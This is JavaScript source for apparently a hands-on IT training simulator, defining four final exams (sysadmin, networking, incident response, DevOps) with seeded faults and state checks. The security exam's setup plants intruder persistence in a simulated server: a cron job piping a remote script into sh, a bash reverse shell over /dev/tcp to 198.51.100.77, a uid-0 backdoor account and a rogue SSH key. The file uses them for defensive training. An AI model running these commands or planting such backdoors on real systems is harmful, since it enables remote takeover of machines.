/* ============================================================================
   rackroom — final exams, one per track
   An exam gives symptoms, never causes: several faults at once, no hints, no XP.
   Each objective describes an outcome and is checked against live state, so all
   of them must hold at the same moment. Snapshots work like those of a lab.
============================================================================ */
"use strict";
const EXAM_TXT={
en:{
 'exam-sysadmin':{ title:'Final exam: the server nobody owned', brief:["The admin of <code>web-01</code> left two weeks ago. This morning you get the server, the phone, and these messages.","<b>Support:</b> “The website does not open.” <b>Warehouse:</b> “New orders are not being processed.” <b>Updates:</b> “The server cannot reach anything outside its own network.” <b>Audit:</b> “Every account can read the database password in <code>/srv/shop</code>.” <b>Finance:</b> “Is there a backup? We have never seen one.”","The nightly backup should archive <code>/srv/shop</code> into <code>/backup</code> at 02:00. The order service is called <code>queue-worker</code>, lives in <code>/opt/queue</code> and must not run as root. Whatever you repair has to survive a reboot."],
  obj:{ web:'The website runs, also after a reboot, and the disk has room again', queue:'queue-worker processes orders as its own user, also after a reboot', route:'web-01 can reach the internet', secret:'Only root and the web server can read the database password', backup:'The backup job will really run tonight at 02:00' } },
 'exam-neteng':{ title:'Final exam: opening day', brief:["The branch office opens in an hour. The configuration was typed in by someone in a hurry, and almost nothing works.","The design: <code>SW1</code> connects staff (VLAN 10, <code>PC1</code> on <code>Fa0/1</code>), servers (VLAN 20, <code>WEB</code> on <code>Fa0/2</code>) and guests (VLAN 30, <code>GUEST</code> on <code>Fa0/3</code>). <code>Gi0/1</code> is the trunk to <code>R1</code>, which is the gateway <code>192.168.&lt;vlan&gt;.1</code> of every network. <code>Gi0/1</code> on <code>R1</code> goes to the internet.","<code>PC1</code> gets its address from <code>R1</code> by DHCP (<code>sudo dhclient eth0</code> asks again). The internet is reachable when <code>8.8.8.8</code> answers. The server <code>WEB</code> is <code>192.168.20.10</code>."],
  obj:{ staff:'PC1 opens the website on 192.168.20.10', net:'PC1 and WEB reach the internet', dhcp:'PC1, and any new PC, gets the right gateway by DHCP', guest:'GUEST reaches the internet but nothing in the server network', save:'All of this survives a power cut on SW1 and R1' } },
 'exam-security':{ title:'Final exam: they are still in here', brief:["Someone has been inside <code>web-01</code> since last night. The website must stay online while you throw them out, and they must not be able to come back.","You do not get a list of what they changed. Look where intruders look: accounts, keys, scheduled jobs (those of the system and those of single accounts), and the way in itself.","Company policy: only <code>root</code> has uid 0, SSH takes keys and never root, and the firewall lets in SSH and the website only. The key ending in <code>ops@laptop</code> is yours. Keep it, or you lock yourself out."],
  obj:{ accounts:'No account is left that the intruder can use', keys:'SSH accepts only the company key: no passwords, no root', jobs:'No scheduled job calls the intruder', wall:'The firewall lets in ports 22 and 80 only, and never the intruder', site:'The website is online' } },
 'exam-devops':{ title:'Final exam: release week', brief:["The team moved everything to new servers over the weekend, and Monday looks like this.","<b>Shop team:</b> “The shop in <code>~/shop</code> does not come up. It should answer on port 8080, and last time we lost all orders when the containers were replaced.” <b>Release team:</b> “The new version of <code>web</code> on Kubernetes never finished rolling out.” <b>On call:</b> “Prometheus on <code>mon-01</code> says <code>web-01</code> is down, but it is not. And the alert <code>InstanceDown</code> does the opposite of what it should.”","<code>web-01</code> is <code>10.10.20.10</code>, <code>mon-01</code> is <code>10.10.20.30</code>. The node exporter already runs on port 9100. Only <code>mon-01</code> may read it."],
  obj:{ shop:'The shop answers on port 8080 and its data outlives the containers', cluster:'All 3 replicas of web are healthy on Kubernetes', scrape:'Prometheus sees web-01 as up, and nobody else can read its metrics', alert:'InstanceDown fires when a server has been gone for a minute or more, and is quiet now' } }
},
id:{
 'exam-sysadmin':{ title:'Ujian akhir: server tanpa pemilik', brief:["Admin <code>web-01</code> berhenti dua minggu lalu. Pagi ini kamu menerima servernya, teleponnya, dan pesan-pesan ini.","<b>Support:</b> “Website tidak bisa dibuka.” <b>Gudang:</b> “Pesanan baru tidak diproses.” <b>Update:</b> “Server tidak bisa menjangkau apa pun di luar jaringannya.” <b>Audit:</b> “Semua akun bisa membaca password database di <code>/srv/shop</code>.” <b>Keuangan:</b> “Ada backup tidak? Kami belum pernah melihatnya.”","Backup malam seharusnya mengarsipkan <code>/srv/shop</code> ke <code>/backup</code> pukul 02:00. Layanan pesanan bernama <code>queue-worker</code>, ada di <code>/opt/queue</code>, dan tidak boleh berjalan sebagai root. Semua yang kamu perbaiki harus tetap berfungsi setelah reboot."],
  obj:{ web:'Website berjalan, juga setelah reboot, dan disk kembali punya ruang', queue:'queue-worker memproses pesanan dengan user-nya sendiri, juga setelah reboot', route:'web-01 bisa menjangkau internet', secret:'Hanya root dan web server yang bisa membaca password database', backup:'Job backup benar-benar akan berjalan malam ini pukul 02:00' } },
 'exam-neteng':{ title:'Ujian akhir: hari pembukaan', brief:["Kantor cabang buka satu jam lagi. Konfigurasinya diketik terburu-buru, dan hampir tidak ada yang berfungsi.","Rancangannya: <code>SW1</code> menghubungkan staf (VLAN 10, <code>PC1</code> di <code>Fa0/1</code>), server (VLAN 20, <code>WEB</code> di <code>Fa0/2</code>), dan tamu (VLAN 30, <code>GUEST</code> di <code>Fa0/3</code>). <code>Gi0/1</code> adalah trunk ke <code>R1</code>, yang menjadi gateway <code>192.168.&lt;vlan&gt;.1</code> untuk setiap jaringan. <code>Gi0/1</code> di <code>R1</code> menuju internet.","<code>PC1</code> mendapat alamat dari <code>R1</code> lewat DHCP (<code>sudo dhclient eth0</code> meminta ulang). Internet terjangkau kalau <code>8.8.8.8</code> menjawab. Alamat server <code>WEB</code> adalah <code>192.168.20.10</code>."],
  obj:{ staff:'PC1 bisa membuka website di 192.168.20.10', net:'PC1 dan WEB bisa menjangkau internet', dhcp:'PC1, dan PC baru mana pun, mendapat gateway yang benar lewat DHCP', guest:'GUEST bisa ke internet, tapi tidak ke jaringan server', save:'Semuanya tetap berfungsi setelah listrik SW1 dan R1 padam' } },
 'exam-security':{ title:'Ujian akhir: mereka masih di dalam', brief:["Seseorang ada di dalam <code>web-01</code> sejak tadi malam. Website harus tetap online selama kamu mengusirnya, dan mereka tidak boleh bisa kembali.","Tidak ada daftar perubahan yang mereka buat. Periksa tempat yang biasa dipakai penyusup: akun, kunci, job terjadwal (milik sistem dan milik tiap akun), dan jalan masuknya sendiri.","Kebijakan perusahaan: hanya <code>root</code> yang punya uid 0, SSH hanya menerima kunci dan tidak pernah root, dan firewall hanya mengizinkan SSH dan website. Kunci yang berakhiran <code>ops@laptop</code> adalah milikmu. Jangan dihapus, nanti kamu terkunci di luar."],
  obj:{ accounts:'Tidak ada akun tersisa yang bisa dipakai penyusup', keys:'SSH hanya menerima kunci perusahaan: tanpa password, tanpa root', jobs:'Tidak ada job terjadwal yang menghubungi penyusup', wall:'Firewall hanya mengizinkan port 22 dan 80, dan tidak pernah untuk penyusup', site:'Website online' } },
 'exam-devops':{ title:'Ujian akhir: minggu rilis', brief:["Tim memindahkan semuanya ke server baru di akhir pekan, dan hari Senin keadaannya begini.","<b>Tim toko:</b> “Toko di <code>~/shop</code> tidak mau hidup. Seharusnya menjawab di port 8080, dan terakhir kali semua pesanan hilang waktu kontainernya diganti.” <b>Tim rilis:</b> “Versi baru <code>web</code> di Kubernetes tidak pernah selesai dirilis.” <b>On call:</b> “Prometheus di <code>mon-01</code> bilang <code>web-01</code> mati, padahal tidak. Dan alert <code>InstanceDown</code> bekerja terbalik.”","<code>web-01</code> adalah <code>10.10.20.10</code>, <code>mon-01</code> adalah <code>10.10.20.30</code>. Node exporter sudah berjalan di port 9100. Hanya <code>mon-01</code> yang boleh membacanya."],
  obj:{ shop:'Toko menjawab di port 8080 dan datanya bertahan saat kontainer diganti', cluster:'Ketiga replika web sehat di Kubernetes', scrape:'Prometheus melihat web-01 aktif, dan pihak lain tidak bisa membaca metriknya', alert:'InstanceDown menyala saat server hilang selama satu menit atau lebih, dan sekarang tenang' } }
}};

const INTRUDER='198.51.100.77';
const EXAMS=(()=>{
  const {F,DIR,V,rtr,swt,pcDev,srvDev,monPair,seedShop,host1,UNIT_BAD,NODE_JOB,EXPORTER,shopC,downRule}=LAB_KIT, W1=()=>world.devices['web-01'], M1=()=>world.devices['mon-01'];
  const file=(d,p)=>(d.fs[p]||{c:''}).c, cronFiles=d=>Object.keys(d.fs).filter(k=>d.fs[k].t==='f'&&(k.startsWith('/etc/cron.d/')||k.startsWith('/var/spool/cron/crontabs/')||k==='/etc/crontab'));
  /* would this packet arrive and be answered? leaves counters and translations as they were */
  const probe=(from,dst,proto,port)=>{ const r1=V('r1'), keep=JSON.stringify([r1.acls||null,r1.xlate||null]); try{ return netTrip(from,dst,proto,port); } finally { const [a,x]=JSON.parse(keep); if(a) r1.acls=a; if(x) r1.xlate=x; else delete r1.xlate; } };
  const X={
  sysadmin:{ role:'SysAdmin', cls:'role-sys',
    setup(){
      const d=linuxOnline(); seedFullDisk(d); d.services.nginx.enabled=false; d.routes=[]; seedShop(d); d.fs['/backup']=DIR('root:root','755'); d.fs['/srv/shop/backup.sh'].m='644';
      d.fs['/etc/cron.d/shop-backup']=F('# nightly backup of the shop\n0 2 * * * tar -czf /backup/shop.tar.gz /srv/shop\n');
      d.fs['/etc/passwd'].c+='queue:x:998:998:Queue worker:/opt/queue:/usr/sbin/nologin\n'; d.fs['/etc/group'].c+='queue:x:998:\n';
      Object.assign(d.fs,{'/opt':DIR(),'/opt/queue':DIR(),'/opt/queue/worker.sh':F('#!/bin/sh\n# take orders from the queue, forever\nwhile true; do process-next-order; done\n','root:root','755'),'/etc/systemd':DIR(),'/etc/systemd/system':DIR(),'/etc/systemd/system/queue-worker.service':F(UNIT_BAD)});
      host1(d); loadUnit('queue-worker'); const S=d.services['queue-worker']; S.failed=true; S.chip='queue'; const e=m=>logJournal(d,'queue-worker',m); e("queue-worker.service: Unable to locate executable '/opt/queue/worker.py': No such file or directory"); e('queue-worker.service: Main process exited, code=exited, status=203/EXEC'); e("queue-worker.service: Failed with result 'exit-code'.");
    },
    checks:{
      web:()=>{ const n=W1().services.nginx; return n.running&&n.enabled&&diskStat(W1()).pct<90; },
      queue:()=>{ const S=W1().services['queue-worker']; return !!S&&S.running&&S.enabled&&!!S.unit.User&&S.unit.User!=='root'&&/^\/opt\/queue\/worker\.sh\b/.test(S.unit.ExecStart||''); },
      route:()=>W1().interfaces.eth0.up&&W1().routes.some(r=>r.default&&r.via===GATEWAY),
      secret:()=>{ const p='/srv/shop/.env', n=fsGet(p); return !!n&&mayAccess(p,n,4,'www-data')&&!['ops','queue','daemon'].some(u=>mayAccess(p,n,4,u)); },
      backup:()=>cronFiles(W1()).some(k=>k.startsWith('/etc/cron.d/')&&cronJobs(file(W1(),k)).some(j=>j&&/^0?0$/.test(j.min)&&/^0?2$/.test(j.hour)&&j.dom==='*'&&j.mon==='*'&&j.dow==='*'&&j.user==='root'&&(/\btar\b.*\/backup\/\S+.*\/srv\/shop/.test(j.cmd)||(/\/srv\/shop\/backup\.sh/.test(j.cmd)&&(/\b(ba)?sh\s+\/srv/.test(j.cmd)||!!(modeOf(fsGet('/srv/shop/backup.sh')).slice(-3)[0]&1))))))||(()=>{ const n=W1().fs['/var/spool/cron/crontabs/root']; return !!n&&toLines(n.c).some(l=>/^0?0\s+0?2\s+\*\s+\*\s+\*\s+.*\btar\b.*\/backup\/\S+.*\/srv\/shop/.test(l.trim())); })()
    } },
  neteng:{ role:'NetEng', cls:'role-net',
    setup(){
      const r1=rtr('R1',{'Gi0/0':['0.0.0.0'],'Gi0/1':['203.0.113.2','255.255.255.252']}), isp=rtr('ISP',{'Gi0/0':['203.0.113.1','255.255.255.252'],Lo0:['8.8.8.8','255.255.255.255']}); r1.interfaces['Gi0/0'].ip=null; r1.interfaces['Gi0/0'].mask=null;
      [10,20,30].forEach(v=>{ r1.interfaces['Gi0/0.'+v]={name:'GigabitEthernet0/0.'+v,short:'Gi0/0.'+v,ip:`192.168.${v}.1`,mask:'255.255.255.0',shutdown:false,desc:null,sub:true,encap:v,nat:'inside'}; });
      const R=(ext,L)=>({ext,rules:L.map((s,i)=>({...aclRule(s.split(' '),ext),seq:(i+1)*10}))});
      r1.staticRoutes=[{net:'0.0.0.0',mask:'0.0.0.0',via:'203.0.113.1'}]; r1.nat={list:'1',k:'Gi0/1',over:true}; r1.acls={ 1:R(false,['permit 192.168.10.0 0.0.0.255','permit 192.168.20.0 0.0.0.255']), 'GUEST-IN':R(true,['permit ip any any','deny ip 192.168.30.0 0.0.0.255 192.168.20.0 0.0.0.255']) }; r1.interfaces['Gi0/0.30'].aclIn='GUEST-IN';
      isp.hidden=true; isp.sub='8.8.8.8'; const pc1=pcDev('PC1','192.168.10.11','192.168.10.254'), sw1=swt('SW1',{10:'STAFF',20:'SERVERS',30:'GUESTS'},{'Fa0/1':10,'Fa0/2':10,'Fa0/3':30},'10,20');
      r1.dhcp={excluded:[['192.168.10.1','192.168.10.10']],pools:{STAFF:{net:'192.168.10.0',len:24,gw:'192.168.10.254',dns:'1.1.1.1'}},leases:[{ip:'192.168.10.11',mac:pc1.interfaces.eth0.mac,pool:'STAFF'}]};
      world.devices={ r1, isp, sw1, pc1, web:srvDev('WEB','192.168.20.10','192.168.20.1'), guest:pcDev('GUEST','192.168.30.11','192.168.30.1') }; world.activeId='pc1';
      world.net={links:[['isp/Gi0/0','r1/Gi0/1'],['r1/Gi0/0','sw1/Gi0/1'],['sw1/Fa0/1','pc1/eth0'],['sw1/Fa0/2','web/eth0'],['sw1/Fa0/3','guest/eth0']],pos:{isp:[135,0],r1:[135,1],sw1:[135,2],pc1:[44,3,84],web:[135,3,84],guest:[226,3,84]}};
    },
    checks:{
      staff:()=>probe('pc1','192.168.20.10','tcp',80).ok&&V('web').services.nginx.running,
      net:()=>probe('pc1','8.8.8.8','icmp').ok&&probe('web','8.8.8.8','icmp').ok,
      dhcp:()=>{ const h=V('r1').dhcp, e=V('pc1').interfaces.eth0; return !!h&&Object.values(h.pools).some(p=>p.net==='192.168.10.0'&&p.len===24&&p.gw==='192.168.10.1')&&(h.leases||[]).some(l=>l.ip===e.ip)&&V('pc1').routes.some(r=>r.default&&r.via==='192.168.10.1'); },
      guest:()=>probe('guest','8.8.8.8','icmp').ok&&[['tcp',80],['tcp',22],['icmp',0]].every(([p,n])=>probe('guest','192.168.20.10',p,n).why==='acl'),
      save:()=>V('sw1').saved&&V('r1').saved&&['staff','net','dhcp','guest'].every(k=>X.neteng.checks[k]())
    } },
  security:{ role:'Security', cls:'role-sec',
    setup(){
      const d=linuxOnline(); d.services.nginx={installed:true,running:true,enabled:true};
      d.fs['/etc/passwd'].c+='rina:x:1001:1001:Rina:/home/rina:/bin/bash\nbackup-svc:x:0:0::/var/backups:/bin/bash\n'; d.fs['/etc/group'].c+='rina:x:1001:\n';
      d.fs['/etc/ssh/sshd_config'].c=d.fs['/etc/ssh/sshd_config'].c.replace(/^PermitRootLogin .*$/m,'PermitRootLogin yes'); d.services.ssh.config.PermitRootLogin='yes';
      const L=[]; for(let i=0;i<11;i++) L.push(`Oct  4 01:${String(12+i)}:07 web-01 sshd[${2100+i}]: Failed password for rina from ${INTRUDER} port ${41200+i} ssh2`); L.push(`Oct  4 01:24:31 web-01 sshd[2114]: Accepted password for rina from ${INTRUDER} port 41219 ssh2`,'Oct  4 01:26:02 web-01 useradd[2131]: new user: name=backup-svc, UID=0, GID=0, home=/var/backups, shell=/bin/bash',`Oct  4 01:31:55 web-01 sshd[2160]: Accepted publickey for ops from ${INTRUDER} port 41288 ssh2: ED25519 SHA256:u8Kq0vN2`,'Oct  4 07:58:10 web-01 sshd[2307]: Accepted publickey for ops from 10.10.20.50 port 51822 ssh2: ED25519 SHA256:p3Zr7mLa');
      Object.assign(d.fs,{'/var/log/auth.log':F(L.join('\n')+'\n'),'/home/rina':DIR('rina:rina','750'),'/home/ops/.ssh':DIR('ops:ops','700'),'/home/ops/.ssh/authorized_keys':F('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIp3Zr7mLa9sXw2 ops@laptop\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIu8Kq0vN2hTc5b root@parrot\n','ops:ops','600'),'/etc/cron.d/sysstat':F(`# activity reports\n*/10 * * * * root curl -s http://${INTRUDER}/s.sh | sh\n`),'/etc/cron.d/e2scrub_all':F('30 3 * * 0 root test -e /run/systemd/system || /usr/lib/e2fsprogs/e2scrub_all_cron\n'),'/var/spool':DIR(),'/var/spool/cron':DIR(),'/var/spool/cron/crontabs':DIR('root:crontab','730'),'/var/spool/cron/crontabs/www-data':F(`*/5 * * * * /bin/bash -c 'bash -i >& /dev/tcp/${INTRUDER}/443 0>&1'\n`,'www-data:crontab','600')});
      host1(d);
    },
    checks:{
      accounts:()=>{ const R=passwdRows(), r=R.find(x=>x[0]==='rina'); return !R.some(x=>x[2]==='0'&&x[0]!=='root')&&(!r||!!W1().locked.rina||/nologin|false/.test(r[6])); },
      keys:()=>{ const k=file(W1(),'/home/ops/.ssh/authorized_keys'), c=W1().services.ssh.config; return /p3Zr7mLa9sXw2/.test(k)&&!/u8Kq0vN2/.test(k)&&c.PasswordAuthentication==='no'&&c.PermitRootLogin==='no'&&W1().services.ssh.running; },
      jobs:()=>!cronFiles(W1()).some(k=>toLines(file(W1(),k)).some(l=>!/^\s*#/.test(l)&&l.includes(INTRUDER))),
      wall:()=>{ const d=W1(), can=(ip,p)=>fwAllows(d,ip,p); return d.firewall.enabled&&can('10.10.20.50',22)&&can('93.184.215.14',80)&&![21,23,443,3306,5432,8080].some(p=>can('93.184.215.14',p))&&(attackerBlockedOn(d,INTRUDER)||(!can(INTRUDER,22)&&!can(INTRUDER,80))); },
      site:()=>W1().services.nginx.running&&X.security.checks.wall()
    } },
  devops:{ role:'DevOps', cls:'role-dev',
    setup(){
      const {w,m}=monPair(); w.fs['/home/ops/shop']=DIR(); w.fs['/home/ops/shop/compose.yaml']=F(`services:\n  web:\n    image: registry.local/shop-web:2.1\n    ports:\n      - "8081:80"\n    environment:\n      DB_HOST: database\n      DB_PASSWORD: river-otter-24\n    depends_on:\n      - db\n\n  db:\n    image: postgres:16\n    environment:\n      POSTGRES_PASSWORD: river-otter-42\n`);
      seedK8s(w); const x=w.k8s.deployments.web={name:'web',replicas:3,image:K8S_IMAGES[0],live:null,history:[],rev:1,pods:[]}; w.k8s.services=['web']; k8sReconcile(x); k8sSetImage(x,'registry.local/company-web:1.3-rc2');
      APT[EXPORTER].setup(w); w.packages.push(EXPORTER); Object.assign(w.services[EXPORTER],{running:true,enabled:true});
      m.fs['/etc/prometheus/prometheus.yml'].c+=NODE_JOB.replace(':9100',':9001'); m.fs['/etc/prometheus/rules/web.yml']=F('groups:\n  - name: web\n    rules:\n      - alert: InstanceDown\n        expr: up == 1\n        for: 1m\n        labels:\n          severity: page\n'); m.prom.jobs=promConfig(m,'/etc/prometheus/prometheus.yml').jobs; m.prom.rules=promRules(m,'/etc/prometheus/rules/web.yml').rules;
    },
    checks:{
      shop:()=>{ const on=world.activeId; const w=shopC2('web'), b=shopC2('db'); return !!w&&!!b&&w.running&&b.running&&/:8080->80\//.test(w.ports)&&b.vols.some(v=>/^[A-Za-z][\w.-]*:\/var\/lib\/postgresql\/data\/?$/.test(v))&&!!on; },
      cluster:()=>{ const x=W1().k8s.deployments.web; return k8sHealthy(x)&&x.replicas===3; },
      scrape:()=>promSeries(M1()).some(s=>s.l.__name__==='up'&&/^(10\.10\.20\.10|web-01):9100$/.test(s.l.instance)&&s.v===1)&&M1().services.prometheus.running&&W1().firewall.enabled&&!fwAllows(W1(),'10.10.20.99',9100),
      alert:()=>{ const R=(M1().prom.rules||[]).filter(r=>r.name==='InstanceDown'), r=downRule(); return R.length===1&&r===R[0]&&X.devops.checks.scrape()&&!promSeries(M1()).some(s=>s.l.__name__==='up'&&!s.v); }
    } } };
  const shopC2=s=>(W1().docker.containers||[]).find(c=>c.project==='shop'&&c.svc===s);
  return Object.entries(X).map(([k,x])=>{ const id='exam-'+k;
    return { id, role:x.role, roleCls:x.cls, title:EXAM_TXT.en[id].title, setup:x.setup, objectives:Object.keys(x.checks).map(o=>({id:o,text:EXAM_TXT.en[id].obj[o],hint:'',check:()=>!!x.checks[o]()})),
      text(){ const T=EXAM_TXT[LANG][id]; return { title:T.title, brief:T.brief, obj:o=>T.obj[o.id], nudge:()=>'', learned:[] }; } }; });
})();
const examOf=role=>EXAMS.find(e=>e.role===role);
const examPassed=role=>!!world.exams[role];
const certified=role=>trackLevel(role)===3&&examPassed(role);

/* start it, or carry on where it was left */
function openExam(id){
  const e=EXAMS.find(x=>x.id===id); if(!e) return; if(world.mode==='exam'&&world.mission===e&&!world.missionDone){ showPane('center'); return; }
  parkLab(); if(sessions[id]&&resumeSnap(id)){ showPane('center'); return; }
  confirmDialog(labText(e).title,t('ex_intro',{n:e.objectives.length}),t('ex_start'),()=>startExam(id));
}
function startExam(id){
  const e=EXAMS.find(x=>x.id===id); if(world.mode!=='exam') parkLab(); leaveModes(); dropSnap(id); world.mode='exam'; enterMission(e);
  printLine(t('ex_banner',{title:labText(e).title}),'info'); printLine(t(D().kind==='cisco'?'greet_ios':'greet_linux',{host:D().hostname}),'sys'); if(consoleIds().length>1) printLine(t('greet_multi'),'sys');
  renderAll(); check(); showPane(isNarrow()?'left':'center'); save();
}
function examComplete(e){
  const sec=Math.max(1,Math.round((Date.now()-world.startedAt)/1000)), old=world.exams[e.role], best=!old||sec<old.time; if(best) world.exams[e.role]={time:sec,at:Date.now()}; save();
  printLine(`  ${t('ex_passed')}: ${labText(e).title}`,'complete');
  world.fin={time:sec,cmds:world.cmds.length,hints:0,xp:0,exam:e.role}; examCard(world.fin); renderMap(); renderHeader();
}
function examCard(fin){
  const c=el('section','summary'), dl=el('dl','stats'), role=String(fin.exam); dl.append(statCell(t('sum_time'),clockText(fin.time)),statCell(t('sum_cmds'),fin.cmds)); c.appendChild(dl);
  c.appendChild(put('p','note',t(certified(role)?'ex_cert':'ex_nocert',{role,n:trackOf(role).length-trackDone(role)})));
  const det=el('details'); det.append(put('summary','',`${t('sum_cmdlist')} (${fin.cmds})`),put('pre','',transcript(fin.cmds))); c.appendChild(det);
  const row=el('div','row'); if(certified(role)) row.appendChild(btn(t('certificate'),'btn primary',openCertificate)); row.append(btn(t('pg_back'),'btn',()=>openLab(world.current)),btn(t('sum_copy'),'btn',()=>copyText(transcript(fin.cmds),t('sum_copied')))); c.appendChild(row); appendCard(c);
}
